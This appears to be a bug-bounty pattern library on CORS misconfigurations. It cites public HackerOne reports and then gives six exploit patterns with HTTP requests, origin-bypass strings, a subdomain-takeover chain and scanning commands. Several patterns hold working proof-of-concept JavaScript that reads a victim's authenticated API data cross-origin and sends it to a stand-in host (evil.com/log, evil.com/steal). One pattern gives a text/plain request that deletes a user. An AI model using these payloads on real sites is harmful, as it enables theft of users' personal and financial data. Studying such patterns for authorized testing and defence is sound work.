# Disclosed Reports — CORS Misconfiguration

Pattern library built from public bug bounty reports. The **7 cited below** are clickable and content-verified; the rest of the patterns are operator knowledge from public disclosures and OWASP guidance. This skill's `report_count` was previously asserted without a backing corpus and is now reconciled to what is actually cited (7), per the convention in this directory's README.

---

## Cited Public Examples

### Reflect-any-origin with credentials → authenticated cross-origin read
- **Source:** A travel-booking site's API reflected an arbitrary `Origin` with credentials enabled, exposing account data (<https://hackerone.com/reports/426165>, $550); a networking vendor's client portals allowed cross-domain requests from outside their own domains, enough to read user information or force actions (<https://hackerone.com/reports/430249>); a gaming platform's support site leaked user email addresses and IDs the same way (<https://hackerone.com/reports/317391>, $500).
- **Pattern shape:** The response echoes the request `Origin` into `Access-Control-Allow-Origin` and also sends `Access-Control-Allow-Credentials: true`. Any page the victim visits can then read authenticated responses with their cookies.
- **Key trick:** Send `Origin: https://evil.example` with a valid session and look for the reflection *plus* the credentials header. Test the preflight (`OPTIONS`) too: a permissive preflight means non-simple requests land as well.
- **Why it matters:** The proof is a response body containing the victim's own data, fetched from an attacker origin — no user interaction beyond loading a page.

### A CORS filter that exists but can be bypassed
- **Source:** A defence program's REST API exposed registered-user data without authentication; the CORS policy was "configured" but bypassable (<https://hackerone.com/reports/768151>).
- **Pattern shape:** The origin check is a substring/suffix match (`endsWith`, `includes`, unanchored regex) or trusts a `null` origin, so `attacker-target.example` or a sandboxed iframe passes. The presence of a CORS policy is not evidence the policy works.
- **Key trick:** Enumerate bypass shapes against the allowlist: `https://target.example.evil.example`, `https://evil-target.example`, `null` from a sandboxed iframe, and a duplicate `Origin` header.
- **Why it matters:** Programs frequently close "CORS misconfiguration" as informational on the strength of a policy existing; the bypass is what makes it payable.

### CORS plus an over-returning endpoint (the chain that pays)
- **Source:** An API server returned more personal data than the UI needed, and the CORS misconfiguration let any origin read it; combined, one click on an attacker URL leaked the user's profile (<https://hackerone.com/reports/924951>).
- **Pattern shape:** Two low-severity issues compose: the endpoint returns PII or entitlement data the caller does not strictly need, and CORS lets an arbitrary origin read the response. Either alone is weak; together it is full cross-origin data theft.
- **Key trick:** Diff the API response against what the UI renders. Extra fields (email, phone, internal IDs, plan/entitlement data) are the payload; then confirm the CORS reflection on the same endpoint.
- **Why it matters:** This is the shape that gets paid rather than triaged as informational.

### CORS on internal, ads, and admin portals
- **Source:** An advertising portal's CORS misconfiguration exposed logged-in users' IDs and usernames (<https://hackerone.com/reports/1006524>); a marketing-intelligence API endpoint leaked paywall/entitlement data cross-origin (<https://hackerone.com/reports/769058>).
- **Pattern shape:** Secondary product surfaces (ads managers, analytics, billing, paywall APIs) get their own CORS policy, written by a different team, and usually the loosest one in the estate.
- **Key trick:** Hunt the second-tier hosts, not the main app: `ads.`, `partner.`, `api-internal.`, `billing.`, plus the endpoints the UI calls with `credentials: include`.
- **Why it matters:** High-signal and under-tested; the data behind these portals is business-sensitive even when it is not PII.


## Pattern 1: Reflect-Any-Origin + Credentials → Full PII Exfil (High, $3,000)

**Endpoint:** `GET /api/v1/user/profile`

**Test request:**
```http
GET /api/v1/user/profile HTTP/1.1
Host: target.com
Origin: https://evil.com
Cookie: session=valid_token
```

**Vulnerable response:**
```http
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true
```

**PoC JavaScript (hosted on evil.com):**
```javascript
fetch('https://target.com/api/v1/user/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://evil.com/log?data=' + btoa(JSON.stringify(d))));
```

**Impact:** Any website can read victim's profile including email, phone, address, financial data.

---

## Pattern 2: Null Origin Bypass via Sandbox iframe (Medium, $1,500)

**Endpoint:** `GET /api/v2/account/balance`

**Vulnerable response to `Origin: null`:**
```
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

**Exploit via sandbox iframe:**
```html
<iframe sandbox="allow-scripts" srcdoc='<script>
  fetch("https://target.com/api/v2/account/balance", {credentials: "include"})
    .then(r => r.json())
    .then(d => top.postMessage(d, "*"));
</script>'></iframe>
<script>
  window.addEventListener("message", e => {
    fetch("https://evil.com/steal?d=" + encodeURIComponent(JSON.stringify(e.data)));
  });
</script>
```

---

## Pattern 3: Subdomain Regex Bypass (High, $2,500)

**Server regex:** `/^https?:\/\/.*\.target\.com$/` (no proper anchoring)

**Bypass:** `Origin: https://evil.target.com.attacker.com`

The regex matches `.target.com` substring anywhere in the origin string.

**Fix:** Use exact subdomain allowlist, not a regex with `.*`.

---

## Pattern 4: Subdomain Takeover + CORS Chain (Critical, $10,000)

**Full chain:**
1. Found dangling CNAME: `static.target.com → target-static.s3.amazonaws.com` (bucket unclaimed)
2. Registered S3 bucket `target-static` → control `static.target.com`
3. `static.target.com` was in the CORS trusted origins list
4. Hosted CORS exploit at `https://static.target.com/poc.html`
5. Exploited → reads authenticated `/api/v1/payments` endpoint

**Impact:** Credentialed data theft from trusted subdomain. Critical chain.

---

## Pattern 5: CORS on Internal Admin API (High, $4,000)

**Endpoint:** `GET /internal/api/admin/users` (supposed to be internal-only via network ACL)

**Misconfiguration:** Reflects origin for `*.target.com` including `beta.target.com` which had stored XSS.

**Chain:**
1. Stored XSS on `beta.target.com`
2. XSS payload makes CORS request to `/internal/api/admin/users`
3. Returns full admin user list

---

## Pattern 6: Pre-flight Bypass on PUT/DELETE (Medium, $1,200)

**Simple request with CORS bypass:** Some endpoints accept `text/plain` content type (not triggering pre-flight) but parse it as JSON.

```http
POST /api/admin/users/delete HTTP/1.1
Origin: https://evil.com
Content-Type: text/plain

{"userId": "victim123"}
```

Server processes as JSON despite `text/plain`, no pre-flight required.

---

## Tool Reference

```bash
# corsy
pip3 install corsy
corsy -u https://target.com -t 10 --headers "Cookie: session=TOKEN"

# nuclei CORS
nuclei -u https://target.com -t cors-misconfiguration.yaml

# Manual bulk scan
while read url; do
  result=$(curl -sI "$url" \
    -H "Origin: https://evil.com" \
    -H "Cookie: session=$SESSION" | grep -i "access-control-allow-origin")
  [ -n "$result" ] && echo "$url: $result"
done < recon/target/api-endpoints.txt

# Test null origin
curl -sI https://target.com/api/me \
  -H "Origin: null" \
  -H "Cookie: session=TOKEN" | grep -i "access-control"
```
